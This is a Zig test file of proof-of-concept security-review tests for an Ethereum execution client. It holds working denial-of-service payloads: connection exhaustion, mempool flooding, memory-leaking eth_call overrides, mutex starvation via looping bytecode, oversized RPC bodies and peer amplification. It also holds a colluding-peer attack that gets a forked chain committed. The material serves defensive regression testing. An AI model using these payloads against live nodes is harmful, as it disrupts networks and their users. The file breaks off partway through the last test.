//! Security review (SECURITY-REVIEW-2026-11.md) proof-of-concept tests: `zig build secpoc`.
//!
//! Each test reproduces one finding over loopback or in process and *asserts the weakness*
//! (so a test here starts failing once its finding is fixed: move it into the module as a
//! regression test that asserts the fixed behaviour, as was done for the fixed findings).
//! Not part of `zig build test`: some open several hundred sockets or allocate ~1 GiB.
//! Ports: 127.0.0.1:49100–49199 only. No traffic leaves the host.

const std = @import("std");
const zest = @import("zest");
const testing = std.testing;
const net = std.Io.net;

fn threadCount() !usize {
    var buf: [4096]u8 = undefined;
    const f = try std.Io.Dir.cwd().readFile(testing.io, "/proc/self/status", &buf);
    const at = std.mem.indexOf(u8, f, "Threads:") orelse return error.NoThreads;
    var it = std.mem.tokenizeAny(u8, f[at + 8 ..], " \t\n");
    return std.fmt.parseInt(usize, it.next().?, 10);
}

const NullHandler = struct {
    fn call(_: *anyopaque, _: std.mem.Allocator, _: []const u8, _: []const std.json.Value) zest.rpc.jsonrpc.Outcome {
        return .{ .result = "null" };
    }
};

fn startServer(port0: u16, opts: zest.rpc.server.Options) !*zest.rpc.server.Server {
    var dummy: u8 = 0;
    const h: zest.rpc.jsonrpc.Handler = .{ .ctx = &dummy, .call = NullHandler.call };
    var port = port0;
    while (port < port0 + 10) : (port += 1) {
        var o = opts;
        o.address = .{ .ip4 = net.Ip4Address.loopback(port) };
        return zest.rpc.server.Server.start(testing.allocator, testing.io, o, h) catch |e| switch (e) {
            error.AddressInUse => continue,
            else => return e,
        };
    }
    return error.AddressInUse;
}

// S1 (fixed): before the fix this asserted `after >= before + n` and printed "400 idle
// connections: server threads 2 -> 402"; now at most `max_connections` (64) are served.
test "S1 (fixed): idle pre-auth connections no longer pin one thread each" {
    const s = try startServer(49110, .{ .secret = @as(zest.rpc.jwt.Secret, @splat(1)) });
    defer s.stop();
    const before = try threadCount();
    const n = 400;
    var socks: [n]net.Stream = undefined;
    for (&socks) |*x| x.* = try (net.IpAddress{ .ip4 = net.Ip4Address.loopback(s.port) }).connect(testing.io, .{ .mode = .stream });
    defer for (socks) |x| x.close(testing.io);
    // Let the accept loop catch up.
    var after: usize = before;
    for (0..100) |_| {
        after = try threadCount();
        if (s.stats.refused.load(.monotonic) + 64 >= n) break;
        try testing.io.sleep(.fromMilliseconds(20), .awake);
    }
    std.debug.print("\n[S1] {d} idle connections (no bytes sent, no JWT): server threads {d} -> {d}\n", .{ n, before, after });
    try testing.expect(after <= before + 64 + 2);
    try testing.expect(s.stats.refused.load(.monotonic) >= n - 64);
}

// ---------------------------------------------------------------------------
// S2: tx pool — no eviction, per-tx (not cumulative) balance check, nonce gaps accepted.

const pool_mod = zest.chain.pool;
const blk = zest.chain.block;
const State = zest.evm.State;
const Address = zest.primitives.Address;

fn poolEnv(st: *State, head: *blk.Header, cfg: *blk.Config) void {
    st.* = State.init(testing.allocator);
    head.* = std.mem.zeroes(blk.Header);
    head.gas_limit = 60_000_000;
    head.gas_used = 30_000_000;
    head.base_fee = 1000; // next base fee 1000
    cfg.* = .{ .fork = .osaka, .chain_id = 1, .blobs = .{ .target = 6, .max = 9, .update_fraction = 5_007_716 } };
}

test "poc S2a: 64 barely-funded senders fill the pool with never-executable txs; honest txs get PoolFull" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var st: State = undefined;
    var head: blk.Header = undefined;
    var cfg: blk.Config = undefined;
    poolEnv(&st, &head, &cfg);
    defer st.deinit();
    var pool = pool_mod.Pool.init(testing.allocator, .{});
    defer pool.deinit();
    // Each attacker account holds the cost of ONE 21,000-gas tx at the minimum fee cap.
    const one_tx: u256 = 21_000 * 1000 + 1;
    var sks: [64][32]u8 = undefined;
    for (&sks, 0..) |*sk, i| {
        sk.* = @splat(0x40);
        sk[31] = @intCast(i + 1);
        (try st.getOrCreate(try pool_mod.testAddress(sk))).balance = one_tx;
    }
    const honest_sk: [32]u8 = @splat(0x99);
    (try st.getOrCreate(try pool_mod.testAddress(&honest_sk))).balance = 1 << 80;
    st.endTx();
    // Nonces 1..64 (account nonce 0): a gap at 0, so none can ever be mined, and none ever leaves.
    for (&sks) |*sk| for (1..65) |nonce| {
        const raw = try pool_mod.signDynamicFee(ar, sk, 1, nonce, 0, 1000, 21_000, @as(Address, @splat(0x77)), 1, "");
        _ = try pool.add(&st, &cfg, &head, raw);
    };
    const good = try pool_mod.signDynamicFee(ar, &honest_sk, 1, 0, 1_000_000_000, 100_000_000_000, 21_000, @as(Address, @splat(0x78)), 1, "");
    const r = pool.add(&st, &cfg, &head, good);
    // The builder finds nothing executable.
    var it = try pool.iterator(ar, &st, 1000);
    const first = it.peek();
    std.debug.print("\n[S2a] pool count {d} (cap 4096) from 64 accounts x {d} wei; honest well-paying tx: {any}; executable candidates: {s}\n", .{ pool.count, one_tx, r, if (first == null) "none" else "some" });
    try testing.expectEqual(@as(usize, 4096), pool.count);
    try testing.expectError(error.PoolFull, r);
    try testing.expect(first == null);
}

test "poc S2b: pooled tx size is bounded only by gas (about 1.6 MB of calldata per tx under Osaka)" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var st: State = undefined;
    var head: blk.Header = undefined;
    var cfg: blk.Config = undefined;
    poolEnv(&st, &head, &cfg);
    defer st.deinit();
    var pool = pool_mod.Pool.init(testing.allocator, .{});
    defer pool.deinit();
    const sk: [32]u8 = @splat(0x41);
    (try st.getOrCreate(try pool_mod.testAddress(&sk))).balance = 1 << 80;
    st.endTx();
    // EIP-7623 floor: 21000 + 10 per zero byte <= 2^24 (EIP-7825): about 1.67 MB of zeros.
    const len = 1_600_000;
    const data = try ar.alloc(u8, len);
    @memset(data, 0);
    const n = 8;
    for (0..n) |nonce| {
        const raw = try pool_mod.signDynamicFee(ar, &sk, 1, nonce, 0, 1000, 1 << 24, @as(Address, @splat(0x77)), 0, data);
        _ = try pool.add(&st, &cfg, &head, raw);
    }
    var bytes: usize = 0;
    for (pool.senders.values()) |list| for (list.items) |e| {
        bytes += e.arena.queryCapacity();
    };
    std.debug.print("\n[S2b] {d} txs of {d} B calldata accepted: {d} MiB held by the pool ({d} B/tx); x 4096 = {d} GiB\n", .{ n, len, bytes >> 20, bytes / n, (bytes / n * 4096) >> 30 });
    try testing.expectEqual(@as(usize, n), pool.count);
    try testing.expect(bytes / n >= len);
}

// ---------------------------------------------------------------------------
// S3: eth_call leaks code into the State arena (overrides and CREATE), user port.

const spec_mod = zest.chain.spec;
const builder = zest.chain.builder;
const engine = zest.rpc.engine;
const eth = zest.rpc.eth;
const rpc = zest.rpc.jsonrpc;

const osaka_only = [_]spec_mod.Activation{.{ .name = "Osaka", .time = 0, .rules = .osaka, .blobs = .{ .target = 6, .max = 9, .update_fraction = 5_007_716 } }};

fn testNode(c: *builder.Chain, ar: std.mem.Allocator, funded: []const Address) !*engine.Node {
    try builder.testChain(c, ar, funded);
    return engine.Node.create(testing.allocator, testing.io, .{ .chain_id = 1, .forks = &osaka_only }, &c.st, c.genesis);
}

fn userCall(ar: std.mem.Allocator, n: *engine.Node, body: []const u8) ![]const u8 {
    return (try rpc.handleLimited(ar, body, eth.handler(n), eth.user_limits)).?;
}

test "poc S3: repeated eth_call with a code override / a contract creation grows the node's State arena for good" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var c: builder.Chain = undefined;
    const from: Address = @splat(0x11);
    const n = try testNode(&c, ar, &.{from});
    defer {
        n.destroy();
        c.st.deinit();
    }
    // 1 MiB of code (zeros = STOP) as an override, sent 20 times (each body about 2 MiB < 5 MiB).
    const code_len = 1 << 20;
    var hexcode: std.ArrayList(u8) = .empty;
    try hexcode.appendNTimes(ar, '0', 2 * code_len);
    const body = try std.fmt.allocPrint(ar, "{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_call\",\"params\":[{{\"from\":\"0x1111111111111111111111111111111111111111\",\"to\":\"0x00000000000000000000000000000000c0dec0de\"}},\"latest\",{{\"0x00000000000000000000000000000000c0dec0de\":{{\"code\":\"0x{s}\"}}}}]}}", .{hexcode.items});
    const cap0 = n.st.arena.queryCapacity();
    const calls = 20;
    for (0..calls) |_| {
        var a2 = std.heap.ArenaAllocator.init(testing.allocator);
        defer a2.deinit();
        const resp = try userCall(a2.allocator(), n, body);
        try testing.expect(std.mem.indexOf(u8, resp, "\"result\":\"0x\"") != null);
    }
    const cap1 = n.st.arena.queryCapacity();
    // No override at all: initcode PUSH2 0x6000 PUSH1 0 RETURN deploys 24 KiB of zeros.
    const create = "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_call\",\"params\":[{\"from\":\"0x1111111111111111111111111111111111111111\",\"data\":\"0x6160006000f3\"},\"latest\"]}";
    const creates = 200;
    for (0..creates) |_| {
        var a2 = std.heap.ArenaAllocator.init(testing.allocator);
        defer a2.deinit();
        _ = try userCall(a2.allocator(), n, create);
    }
    const cap2 = n.st.arena.queryCapacity();
    std.debug.print("\n[S3] State arena: {d} KiB -> {d} KiB after {d} eth_call with a 1 MiB code override -> {d} KiB after {d} creating eth_calls (24 KiB each); never freed\n", .{ cap0 >> 10, cap1 >> 10, calls, cap2 >> 10, creates });
    try testing.expect(cap1 - cap0 >= calls * code_len);
    try testing.expect(cap2 - cap1 >= creates * 24 * 1024);
}

// ---------------------------------------------------------------------------
// S4: user RPC holds the Engine API mutex; a batch keeps the CL waiting.

const BatchCtx = struct { n: *engine.Node, body: []const u8, ns: i96 = 0 };

fn runBatch(ctx: *BatchCtx) void {
    var a = std.heap.ArenaAllocator.init(testing.allocator);
    defer a.deinit();
    const t0 = std.Io.Clock.awake.now(testing.io).nanoseconds;
    _ = userCall(a.allocator(), ctx.n, ctx.body) catch {};
    ctx.ns = std.Io.Clock.awake.now(testing.io).nanoseconds - t0;
}

test "poc S4: concurrent unauthenticated eth_calls queue the Engine API behind all of them" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var c: builder.Chain = undefined;
    const from: Address = @splat(0x11);
    const n = try testNode(&c, ar, &.{from});
    defer {
        n.destroy();
        c.st.deinit();
    }
    // An endless loop (JUMPDEST PUSH0 JUMP) run to the gas cap (2^24 under Osaka) per element.
    const one = "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_call\",\"params\":[{\"from\":\"0x1111111111111111111111111111111111111111\",\"to\":\"0x000000000000000000000000000000000000100f\"},\"latest\",{\"0x000000000000000000000000000000000000100f\":{\"code\":\"0x5b5f56\"}}]}";
    var t1 = BatchCtx{ .n = n, .body = one };
    runBatch(&t1);
    var batch: std.ArrayList(u8) = .empty;
    try batch.append(ar, '[');
    for (0..10) |i| {
        if (i > 0) try batch.append(ar, ',');
        try batch.appendSlice(ar, one);
    }
    try batch.append(ar, ']');
    // K connections (the server allows 64), each with a batch of 10 such calls.
    const K = 8;
    var ctxs: [K]BatchCtx = undefined;
    var ths: [K]std.Thread = undefined;
    for (&ctxs, &ths) |*cx, *th| {
        cx.* = .{ .n = n, .body = batch.items };
        th.* = try std.Thread.spawn(.{ .stack_size = 256 << 20 }, runBatch, .{cx});
    }
    try testing.io.sleep(.fromMilliseconds(@intCast(@divFloor(t1.ns, std.time.ns_per_ms) * 2 + 5)), .awake);
    // The CL's call (any engine method takes the same mutex).
    const e0 = std.Io.Clock.awake.now(testing.io).nanoseconds;
    const resp = (try rpc.handle(ar, "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"engine_exchangeCapabilities\",\"params\":[[]]}", n.handler())).?;
    const waited = std.Io.Clock.awake.now(testing.io).nanoseconds - e0;
    for (ths) |th| th.join();
    std.debug.print("\n[S4] one eth_call at the gas cap holds the node mutex {d} ms; with {d} connections sending batches of 10, an engine call waited {d} ms\n", .{ @divFloor(t1.ns, std.time.ns_per_ms), K, @divFloor(waited, std.time.ns_per_ms) });
    try testing.expect(std.mem.indexOf(u8, resp, "result") != null);
    try testing.expect(waited >= t1.ns);
}

// ---------------------------------------------------------------------------
// S6 / S7: sync over devp2p (scripted peers on 127.0.0.1, real RLPx).

const p2p = zest.p2p;
const testpeer = p2p.testpeer;
const peers = p2p.peers;
const sync_dl = zest.sync.download;
const store_mod = zest.sync.store;

fn mgrConfig(chain: *const testpeer.Chain) peers.Config {
    return .{
        .net = chain.network(),
        .sk = @splat(0x70),
        .allow_private = true,
        .dial_interval_ms = 0,
        .dial_timeout_ms = 2000,
        .redial_min_ms = 200,
        .too_many_backoff_ms = 200,
        .fail_backoff_ms = 200,
        .request_timeout_ms = 1000,
        .frame_timeout_ms = 2000,
        .ping_interval_ms = 1000,
    };
}

const Rig = struct {
    servers: std.ArrayList(*testpeer.Server) = .empty,
    mgr: *peers.Manager,
    mem: store_mod.MemStore,
    dl: sync_dl.Downloader,

    fn init(r: *Rig, chain: *const testpeer.Chain, cfg: sync_dl.Config) !void {
        r.* = .{ .mgr = try peers.Manager.init(testing.allocator, testing.io, mgrConfig(chain)), .mem = .init(testing.allocator), .dl = undefined };
        r.dl = .init(testing.allocator, testing.io, r.mgr, r.mem.store(), cfg);
    }

    fn add(r: *Rig, chain: *const testpeer.Chain, opts: testpeer.Options) !*testpeer.Server {
        const srv = try testpeer.Server.start(testing.allocator, testing.io, chain, opts, @intCast(0x80 + r.servers.items.len));
        try r.servers.append(testing.allocator, srv);
        _ = r.mgr.addCandidate(srv.node(), 1);
        return srv;
    }

    fn deinit(r: *Rig) void {
        r.mgr.stop();
        for (r.servers.items) |s| s.stop();
        r.servers.deinit(testing.allocator);
        r.dl.deinit();
        r.mem.deinit();
        r.mgr.deinit();
    }
};

test "poc S6: two colluding peers get the honest peer banned and their fork committed" {
    const gpa = testing.allocator;
    var chain = try testpeer.Chain.init(gpa, 800);
    defer chain.deinit();
    var fork = try testpeer.Chain.initFork(gpa, 800, 50, 0x99);
    defer fork.deinit();
    var r: Rig = undefined;
    try r.init(&chain, .{ .genesis_hash = chain.genesis(), .last = 799 });
    defer r.deinit();
    // The honest peer alone first: its chain is linked (unconfirmed).
    _ = try r.add(&chain, .{});
    const t0 = r.dl.nowMs();
    while (r.dl.linkedEnd() < 800 and r.dl.nowMs() - t0 < 5000) _ = try r.dl.step(20);
    try testing.expectEqual(@as(u64, 800), r.dl.linkedEnd());
    try testing.expectEqual(@as(u64, 0), r.dl.confirmed_end);
    // Two attacker identities (one process, one IP) serving the same fork from block 50.
    _ = try r.add(&fork, .{});
    _ = try r.add(&fork, .{ .delay_ms = 10 });
    _ = try r.dl.run(r.dl.nowMs() + 20_000);
    try testing.expect(r.dl.done());
    const head = r.mem.hashes.items[799];
    const committed_fork = std.mem.eql(u8, &head, &fork.headers[799].hash);
    std.debug.print("\n[S6] committed head = {s} chain; rollbacks {d}, bans {d}\n", .{ if (committed_fork) "the attackers'" else "the honest", r.dl.stats.rollbacks, r.mgr.stats.bans });
    try testing.expect(committed_fork);
    try testing.expect(r.dl.stats.rollbacks >= 1);
    try testing.expect(r.mgr.stats.bans >= 1);
}

/// A chain whose blocks from `fork_at` on carry one `tx_len`-byte transaction each.
fn fatFork(gpa: std.mem.Allocator, base: *const testpeer.Chain, fork_at: usize, n: usize, tx_len: usize) !testpeer.Chain {
    const rlp = zest.rlp;
    const trie = zest.trie;
    var c: testpeer.Chain = .{ .arena = .init(gpa), .headers = undefined, .bodies = undefined, .schedule = undefined };
    errdefer c.arena.deinit();
    const ar = c.arena.allocator();
    c.headers = try ar.alloc(p2p.eth.Header, n);
    c.bodies = try ar.alloc([]const u8, n);
    for (0..fork_at) |i| {
        c.headers[i] = base.headers[i];
        c.bodies[i] = base.bodies[i];
        try c.by_hash.put(ar, c.headers[i].hash, @intCast(i));
    }
    var parent = c.headers[fork_at - 1].hash;
    const empty_root = try trie.orderedRoot(ar, &.{});
    for (fork_at..n) |i| {
        // One "typed tx": 0x02 ‖ rlp([i, <tx_len zero bytes>]).
        var t: std.ArrayList(u8) = .empty;
        try t.append(ar, 0x02);
        const l = try rlp.beginList(&t, ar);
        try rlp.appendUint(&t, ar, @as(u64, i));
        const zeros = try ar.alloc(u8, tx_len);
        @memset(zeros, 0);
        try rlp.appendBytes(&t, ar, zeros);
        rlp.endList(&t, l);
        var body: std.ArrayList(u8) = .empty;
        const m = try rlp.beginList(&body, ar);
        const tl = try rlp.beginList(&body, ar);
        try rlp.appendBytes(&body, ar, t.items);
        rlp.endList(&body, tl);
        try rlp.appendListHeader(&body, ar, 0);
        try rlp.appendListHeader(&body, ar, 0);
        rlp.endList(&body, m);
        c.bodies[i] = body.items;
        const tx_root = try trie.orderedRoot(ar, &.{t.items});
        const raw = try p2p.eth.makeHeader(ar, parent, i, tx_root, empty_root);
        c.headers[i] = try p2p.eth.parseHeader(try rlp.decode(raw));
        parent = c.headers[i].hash;
        try c.by_hash.put(ar, parent, @intCast(i));
    }
    c.schedule = .{ .genesis = c.headers[0].hash, .blocks = &.{}, .times = &.{} };
    return c;
}

test "poc S7: one peer makes the downloader hold unconfirmed bodies with no byte budget" {
    const gpa = testing.allocator;
    var chain = try testpeer.Chain.init(gpa, 10);
    defer chain.deinit();
    const n = 160;
    const tx_len = 1 << 20;
    var fat = try fatFork(gpa, &chain, 10, n, tx_len);
    defer fat.deinit();
    var r: Rig = undefined;
    try r.init(&chain, .{ .genesis_hash = chain.genesis(), .last = n - 1 });
    defer r.deinit();
    _ = try r.add(&fat, .{ .max_items = 8 }); // answers of 8 MiB (the cap is 16 MiB per message)
    const t0 = r.dl.nowMs();
    while (r.dl.bodies.count() < n and r.dl.nowMs() - t0 < 15_000) _ = try r.dl.step(20);
    var held: usize = 0;
    var it = r.dl.bodies.valueIterator();
    while (it.next()) |b| held += b.len;
    std.debug.print("\n[S7] one peer, nothing confirmed or committed ({d} blocks stored): {d} MiB of bodies held for {d} unconfirmed blocks (lookahead 8192, messages up to 16 MiB)\n", .{ r.mem.blocks.items.len, held >> 20, r.dl.bodies.count() });
    try testing.expectEqual(@as(usize, 0), r.mem.blocks.items.len);
    try testing.expect(held >= (n - 10) * tx_len);
}

// ---------------------------------------------------------------------------
// S8: eth_getLogs filter size (addresses / topic alternatives) is bounded only by the body.

/// fcU(attributes) → getPayloadV5 → newPayloadV4 → fcU(head): one (empty) block.
fn mine(ar: std.mem.Allocator, eh: rpc.Handler, head: [32]u8, ts: u64) ![32]u8 {
    const z = "0x0000000000000000000000000000000000000000000000000000000000000000";
    const fcu = try std.fmt.allocPrint(ar, "{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"engine_forkchoiceUpdatedV3\",\"params\":[{{\"headBlockHash\":\"0x{x}\",\"safeBlockHash\":\"{s}\",\"finalizedBlockHash\":\"{s}\"}},{{\"timestamp\":\"0x{x}\",\"prevRandao\":\"{s}\",\"suggestedFeeRecipient\":\"0x{x}\",\"withdrawals\":[],\"parentBeaconBlockRoot\":\"{s}\"}}]}}", .{ &head, z, z, ts, z, &@as(Address, @splat(0xfe)), z });
    const r1 = try std.json.parseFromSliceLeaky(std.json.Value, ar, (try rpc.handle(ar, fcu, eh)).?, .{});
    const id = r1.object.get("result").?.object.get("payloadId").?.string;
    const gpb = try std.fmt.allocPrint(ar, "{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"engine_getPayloadV5\",\"params\":[\"{s}\"]}}", .{id});
    const gp = (try std.json.parseFromSliceLeaky(std.json.Value, ar, (try rpc.handle(ar, gpb, eh)).?, .{})).object.get("result").?;
    const ep = gp.object.get("executionPayload").?;
    const np = try std.fmt.allocPrint(ar, "{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"engine_newPayloadV4\",\"params\":[{f},[],\"{s}\",{f}]}}", .{ std.json.fmt(ep, .{}), z, std.json.fmt(gp.object.get("executionRequests").?, .{}) });
    _ = try rpc.handle(ar, np, eh);
    const bh = ep.object.get("blockHash").?.string;
    const f2 = try std.fmt.allocPrint(ar, "{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"engine_forkchoiceUpdatedV3\",\"params\":[{{\"headBlockHash\":\"{s}\",\"safeBlockHash\":\"{s}\",\"finalizedBlockHash\":\"{s}\"}},null]}}", .{ bh, z, z });
    _ = try rpc.handle(ar, f2, eh);
    var out: [32]u8 = undefined;
    _ = try std.fmt.hexToBytes(&out, bh[2..]);
    return out;
}

// S8 (fixed in eth.zig): before the fix this printed "eth_getLogs with 116502 addresses over 64
// blocks: 4659 ms (72796 us/block) -> the 10,000-block range limit = 727 s holding the node mutex".
test "S8 (fixed): a maximal eth_getLogs filter is cheap per block; an oversized one is refused" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var c: builder.Chain = undefined;
    const from: Address = @splat(0x11);
    const n = try testNode(&c, ar, &.{from});
    defer {
        n.destroy();
        c.st.deinit();
    }
    const blocks = 64;
    var head = c.genesis.hash;
    for (0..blocks) |i| head = try mine(ar, n.handler(), head, 1000 + 12 * (i + 1));
    // A 5 MiB body (the user port's limit) holds about 110k addresses; none occurs in a log.
    // The old attack (a 5 MiB body of ~110k addresses) is refused now.
    var big: std.ArrayList(u8) = .empty;
    try big.appendSlice(ar, "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getLogs\",\"params\":[{\"fromBlock\":\"0x1\",\"toBlock\":\"latest\",\"address\":[");
    var k: usize = 0;
    while (big.items.len < eth.user_max_body - 200) : (k += 1) {
        if (k > 0) try big.append(ar, ',');
        try big.print(ar, "\"0x{x:0>40}\"", .{k + 1});
    }
    try big.appendSlice(ar, "]}]}");
    // (Refused by the JSON value cap of S10 first; without it, by the address cap: -32602.)
    const big_resp = try userCall(ar, n, big.items);
    try testing.expect(std.mem.indexOf(u8, big_resp, "-32602") != null or std.mem.indexOf(u8, big_resp, "too many values") != null);
    // The largest accepted filter: 1000 addresses and 4 positions of 1000 topics, none present.
    var body: std.ArrayList(u8) = .empty;
    try body.appendSlice(ar, "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getLogs\",\"params\":[{\"fromBlock\":\"0x1\",\"toBlock\":\"latest\",\"address\":[");
    for (0..1000) |i| try body.print(ar, "{s}\"0x{x:0>40}\"", .{ if (i == 0) "" else ",", i + 1 });
    try body.appendSlice(ar, "],\"topics\":[");
    for (0..4) |p| {
        try body.appendSlice(ar, if (p == 0) "[" else ",[");
        for (0..1000) |i| try body.print(ar, "{s}\"0x{x:0>64}\"", .{ if (i == 0) "" else ",", p * 1000 + i + 1 });
        try body.append(ar, ']');
    }
    try body.appendSlice(ar, "]}]}");
    const t0 = std.Io.Clock.awake.now(testing.io).nanoseconds;
    const resp = try userCall(ar, n, body.items);
    const us = @divFloor(std.Io.Clock.awake.now(testing.io).nanoseconds - t0, std.time.ns_per_us);
    std.debug.print("\n[S8] eth_getLogs, 1000 addresses + 4x1000 topics over {d} blocks: {d} us ({d} us/block; parsing included)\n", .{ blocks, us, @divFloor(us, blocks) });
    try testing.expect(std.mem.indexOf(u8, resp, "\"result\":[]") != null);
}

// ---------------------------------------------------------------------------
// S9: eth_feeHistory reward percentiles are bounded only by the body.

// S9 (fixed in eth.zig): before the fix this printed "1310697 percentiles x 8 blocks: 1555 MiB
// allocated, 67 MiB answer, 1108 ms; at the 1,024-block limit: ~194 GiB".
test "S9 (fixed): eth_feeHistory with ~1.3M percentiles is refused before any work" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var c: builder.Chain = undefined;
    const from: Address = @splat(0x11);
    const n = try testNode(&c, ar, &.{from});
    defer {
        n.destroy();
        c.st.deinit();
    }
    const blocks = 8;
    var head = c.genesis.hash;
    for (0..blocks) |i| head = try mine(ar, n.handler(), head, 1000 + 12 * (i + 1));
    var body: std.ArrayList(u8) = .empty;
    try body.appendSlice(ar, "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_feeHistory\",\"params\":[\"0x400\",\"latest\",[");
    var k: usize = 0;
    while (body.items.len < eth.user_max_body - 16) : (k += 1) try body.appendSlice(ar, if (k == 0) "100" else ",100");
    try body.appendSlice(ar, "]]}");
    var a2 = std.heap.ArenaAllocator.init(testing.allocator);
    defer a2.deinit();
    const t0 = std.Io.Clock.awake.now(testing.io).nanoseconds;
    const resp = try userCall(a2.allocator(), n, body.items);
    const ms = @divFloor(std.Io.Clock.awake.now(testing.io).nanoseconds - t0, std.time.ns_per_ms);
    const mem = a2.queryCapacity();
    std.debug.print("\n[S9] {d} percentiles x {d} blocks: {d} MiB allocated, {d} B answer, {d} ms\n", .{ k, blocks, mem >> 20, resp.len, ms });
    // (The allocation left is the JSON parse of the 5 MiB body itself: S10.)
    try testing.expect(std.mem.indexOf(u8, resp, "-32602") != null or std.mem.indexOf(u8, resp, "too many values") != null);
}

// ---------------------------------------------------------------------------
// S10: JSON parse amplification before any method runs (user port: no authentication).

// S10 (fixed in jsonrpc.zig + eth.user_limits.max_values): before the fix this printed
// "5242877 B body (one array of 2621438 zeros) -> 1012 MiB parsed before the answer
// {"jsonrpc":"2.0","id":null,"error":{"code":-32600,...; x 64 connections = 63 GiB".
test "S10 (fixed): a 5 MiB body of small JSON values is refused before parsing" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var body: std.ArrayList(u8) = .empty;
    try body.append(ar, '[');
    while (body.items.len < eth.user_max_body - 4) try body.appendSlice(ar, if (body.items.len == 1) "0" else ",0");
    try body.append(ar, ']');
    var dummy: u8 = 0;
    const h: rpc.Handler = .{ .ctx = &dummy, .call = NullHandler.call };
    var a2 = std.heap.ArenaAllocator.init(testing.allocator);
    defer a2.deinit();
    const resp = (try rpc.handleLimited(a2.allocator(), body.items, h, eth.user_limits)).?;
    const mem = a2.queryCapacity();
    std.debug.print("\n[S10] {d} B body (one array of {d} zeros) -> {d} MiB parsed before the answer {s}; x 64 connections = {d} GiB\n", .{ body.items.len, body.items.len / 2, mem >> 20, resp[0..@min(resp.len, 60)], (mem * 64) >> 30 });
    try testing.expect(std.mem.indexOf(u8, resp, "too many values") != null);
    try testing.expect(mem < 1 << 20);
}

// ---------------------------------------------------------------------------
// S11: serving — bytes out per byte in (no per-peer request rate limit).

test "poc S11: GetBlockBodies naming one 1 MiB block 1024 times: ~37 KB in, >2 MiB out, as often as the peer likes" {
    const serve = p2p.serve;
    const gpa = testing.allocator;
    var mc = serve.MemChain.init(gpa);
    defer mc.deinit();
    var arena = std.heap.ArenaAllocator.init(gpa);
    defer arena.deinit();
    const ar = arena.allocator();
    // Block 0 small, block 1 with a 1 MiB body (any block a peer can name: the largest on chain).
    const big = try ar.alloc(u8, 1 << 20);
    @memset(big, 0xab);
    var body: std.ArrayList(u8) = .empty;
    const m = try zest.rlp.beginList(&body, ar);
    const tl = try zest.rlp.beginList(&body, ar);
    try zest.rlp.appendBytes(&body, ar, big);
    zest.rlp.endList(&body, tl);
    try zest.rlp.appendListHeader(&body, ar, 0);
    zest.rlp.endList(&body, m);
    const empty = [_]u8{0xc0};
    const z: [32]u8 = @splat(0);
    const h0 = try p2p.eth.makeHeader(ar, z, 0, z, z);
    try mc.add(h0, &.{ 0xc2, 0xc0, 0xc0 }, &empty, true);
    const h1 = try p2p.eth.makeHeader(ar, zest.keccak.hash(h0), 1, z, z);
    try mc.add(h1, body.items, &empty, true);
    const hash1 = zest.keccak.hash(h1);
    var hashes: [1024][32]u8 = undefined;
    for (&hashes) |*x| x.* = hash1;
    const req = try p2p.eth.encodeGetBlockBodies(gpa, 7, &hashes);
    defer gpa.free(req);
    const a = (try serve.answer(gpa, mc.provider(), 69, p2p.eth.Code.get_block_bodies, req, .{})).?;
    defer gpa.free(a.payload);
    // Headers: 1024 by number from a ~10-byte request.
    const hreq = try p2p.eth.encodeGetBlockHeaders(gpa, 8, .{ .origin = .{ .number = 0 }, .limit = 1024 });
    defer gpa.free(hreq);
    const ha = (try serve.answer(gpa, mc.provider(), 69, p2p.eth.Code.get_block_headers, hreq, .{})).?;
    defer gpa.free(ha.payload);
    std.debug.print("\n[S11] bodies: {d} B request -> {d} B answer ({d} items, x{d}); headers: {d} B -> {d} B; no rate limit per peer in peers.sessionLoop\n", .{ req.len, a.payload.len, a.items, a.payload.len / req.len, hreq.len, ha.payload.len });
    try testing.expect(a.payload.len >= 2 << 20);
}

// ---------------------------------------------------------------------------
// S19: blob pool — KZG verification and v0→v1 cell-proof conversion run before the cheap checks.

test "poc S19: an unfunded sender's 6-blob version-0 sidecar costs full KZG work before InsufficientFunds" {
    const blobtx = zest.chain.blobtx;
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const ar = arena.allocator();
    var st: State = undefined;
    var head: blk.Header = undefined;
    var cfg: blk.Config = undefined;
    poolEnv(&st, &head, &cfg);
    defer st.deinit();
    head.excess_blob_gas = 0;
    var pool = pool_mod.Pool.init(testing.allocator, .{});
    defer pool.deinit();
    const sk: [32]u8 = @splat(0x5c); // never funded
    // Built once (the attacker can replay the same bytes: nothing is remembered on rejection).
    const t = try blobtx.makeNetworkTx(ar, &sk, 1, 0, 1, 1000, 1000, 6, 7, 0);
    const reps = 3;
    var e: ?anyerror = null;
    const t0 = std.Io.Clock.awake.now(testing.io).nanoseconds;
    for (0..reps) |_| {
        _ = pool.add(&st, &cfg, &head, t.raw) catch |x| {
            e = x;
        };
    }
    const ms = @divFloor(std.Io.Clock.awake.now(testing.io).nanoseconds - t0, std.time.ns_per_ms * reps);
    std.debug.print("\n[S19] {d} B eth_sendRawTransaction (6 blobs, version-0 sidecar, unfunded sender) -> {any} after {d} ms of KZG work each (under the node mutex on the RPC path)\n", .{ t.raw.len, e, ms });
